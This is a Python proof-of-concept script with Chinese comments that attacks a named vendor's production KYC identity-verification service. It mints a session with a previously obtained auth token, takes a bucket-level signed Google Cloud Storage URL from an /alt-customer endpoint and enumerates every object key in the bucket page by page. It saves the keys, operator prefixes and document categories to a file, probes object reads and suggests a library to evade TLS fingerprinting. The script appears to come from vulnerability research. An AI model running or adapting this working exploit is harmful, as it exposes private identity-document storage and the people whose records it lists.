#!/usr/bin/env python3
# Tecalis ms-kyc /alt-customer 桶级签名 → 全桶 ListBucket 分页枚举
# 依赖: pip install requests（或 curl_cffi 以规避 TLS 指纹）
# 前置: 已按 kb id 1454 的自助令牌链取得 Tecalis auth_token（约 570 字符）
# 注意: 本机有系统代理时 trust_env=False，否则会拿到代理页造成假 200 / 假 XML
import os, re, time, json, urllib.parse
import requests

KYC   = "https://ms-kyc.identity.tecalis.com"
AUTH  = os.environ["TECALIS_AUTH_TOKEN"]          # 来自 BFF /bff/api/clients/tecalis/IndentityToken
UA    = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

s = requests.Session()
s.trust_env = False                                # 关键：不走系统代理
s.headers.update({"User-Agent": UA, "Accept": "application/json, text/plain, */*",
                  "Content-Type": "application/json", "Origin": KYC, "Referer": KYC + "/"})

# ---------- Step 1: 铸 KYC 会话 ----------
lg = s.post(KYC + "/login", json={"auth_token": AUTH}, timeout=45)
print("[login]", lg.status_code, lg.text[:200])
assert lg.status_code == 200 and lg.json().get("code") == 200, "login 失败，换新 auth_token"

# ---------- Step 2: 取桶级签名 ----------
alt = s.post(KYC + "/alt-customer", json={"auth_token": AUTH}, timeout=45).json()
temps = ((alt.get("data") or {}).get("images") or {}).get("temp") or []
assert temps, "/alt-customer 无 images.temp，签名未下发"
signed = temps[0]
print("[signed]", signed[:160], "...")
u = urllib.parse.urlsplit(signed)
BUCKET = u.path.lstrip("/")                        # 桶名
QS     = urllib.parse.parse_qs(u.query, keep_blank_values=True)
GDID   = QS["GoogleAccessId"][0]; EXP = QS["Expires"][0]; SIG = QS["Signature"][0]
# 判据：桶级签名 —— 路径只有一个桶名，签名串不绑定对象

def list_page(marker=None):
    q = {"GoogleAccessId": GDID, "Expires": EXP, "Signature": SIG}
    if marker:
        q["marker"] = marker
    url = f"{u.scheme}://{u.netloc}/{urllib.parse.quote(BUCKET)}?" + \
          "&".join(f"{k}={urllib.parse.quote(str(v), safe='')}" for k, v in q.items())
    r = s.get(url, timeout=60)
    return r

# ---------- Step 3+4: 分页枚举 ----------
RE_KEY  = re.compile(r"<Key>(.*?)</Key>")
RE_GEN  = re.compile(r"<Generation>(\d+)</Generation>")
RE_NXT  = re.compile(r"<NextMarker>(.*?)</NextMarker>")
RE_TRUNC= re.compile(r"<IsTruncated>(true|false)</IsTruncated>")

keys, gens, marker, page = [], [], None, 0
while True:
    page += 1
    r = list_page(marker)
    if r.status_code == 400 and "ExpiredToken" in r.text:
        print(f"[page {page}] 400 ExpiredToken —— 签名过期，需重新 login+alt-customer")
        break
    if r.status_code != 200 or "<ListBucketResult>" not in r.text:
        print(f"[page {page}] {r.status_code} 非列表响应（可能是对象级签名/代理页）: {r.text[:160]}")
        break
    ks = RE_KEY.findall(r.text)
    keys += ks
    gens += [int(g) / 1000 for g in RE_GEN.findall(r.text)]
    print(f"[page {page}] keys={len(ks)} total={len(keys)}")
    if RE_TRUNC.search(r.text) and RE_TRUNC.search(r.text).group(1) == "true":
        marker = RE_NXT.search(r.text).group(1)
        time.sleep(0.3)                              # 温和限速
    else:
        break

ops = sorted({k.split("/", 1)[0] for k in keys})
cat = {}
for k in keys:
    parts = k.split("/")
    c = "/".join(parts[1:3]) if len(parts) >= 3 else "?"
    cat[c] = cat.get(c, 0) + 1
print(f"TOTAL keys {len(keys)}  ops {len(ops)}  categories {cat}")
if gens:
    print("Generation range", time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(min(gens))),
          "~", time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(max(gens))), "UTC")
json.dump({"keys": keys, "ops": ops, "categories": cat}, open("gcs_keys.json", "w"))

# ---------- Step 5: 对象读取边界（预期 403，作为危害上限佐证）----------
if keys:
    sample = keys[0]
    r2 = s.get(f"{u.scheme}://{u.netloc}/{BUCKET}/{sample}?"
               f"GoogleAccessId={urllib.parse.quote(GDID)}&Expires={EXP}&Signature={urllib.parse.quote(SIG)}",
               timeout=45)
    print("[object GET]", r2.status_code, r2.text[:200])
    # 预期 403 <Code>SignatureDoesNotMatch</Code> —— 签名逐对象绑定